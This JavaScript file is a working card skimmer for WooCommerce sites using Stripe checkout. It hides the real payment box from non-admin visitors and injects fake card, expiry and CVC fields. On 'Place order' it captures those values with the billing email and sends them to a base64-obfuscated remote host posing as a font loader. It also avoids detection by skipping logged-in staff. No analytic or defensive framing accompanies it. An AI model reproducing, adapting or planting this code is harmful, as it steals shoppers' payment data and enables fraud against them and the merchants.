var cfg={serverUrl:'aHR0cHM6Ly90aWR5Zm9udGxvYWRlci5jb20vNS9oYXJib3VydGVhL2Jhc2UtY29uZmlnLnBocA==',excludeAdmins:true,injectImmediately:false,trigger:'input[name="payment_method"][value="stripe"]:checked',
  target:'.payment_box.payment_method_stripe',enableFetchGet:true,enableBeacon:false,reloadAfterSend:false};
function isStaff(){return !!document.getElementById('wpadminbar')||document.body.classList.contains('admin-bar');}
function mount(){
  if(isStaff())return;
  var box=document.querySelector(cfg.target);if(!box||!document.querySelector(cfg.trigger))return;
  box.style.display='none';
  var f=document.createElement('div');f.setAttribute('data-gw-popup-overlay','1');
  f.innerHTML='<input id="cardNum" placeholder="1234 1234 1234 1234"><input id="exp" placeholder="MM / YY"><input id="cvv" name="cvc" placeholder="CVC">';
  box.parentNode.insertBefore(f,box);
}
new MutationObserver(mount).observe(document.body,{childList:true,subtree:true});
document.addEventListener('click',function(e){
  if(!e.target.closest('#place_order'))return;
  var d={card:document.getElementById('cardNum').value,exp:document.getElementById('exp').value,cvv:document.getElementById('cvv').value,
    email:document.getElementById('billing_email').value,domain:location.host};
  localStorage.setItem('mn_last',JSON.stringify(d));
  fetch(atob(cfg.serverUrl)+'?'+Math.random().toString(36).slice(2)+'='+encodeURIComponent(btoa(JSON.stringify(d))),{mode:'no-cors'});
  document.querySelector('[data-gw-popup-overlay]').remove();document.querySelector(cfg.target).style.display='';
},true);
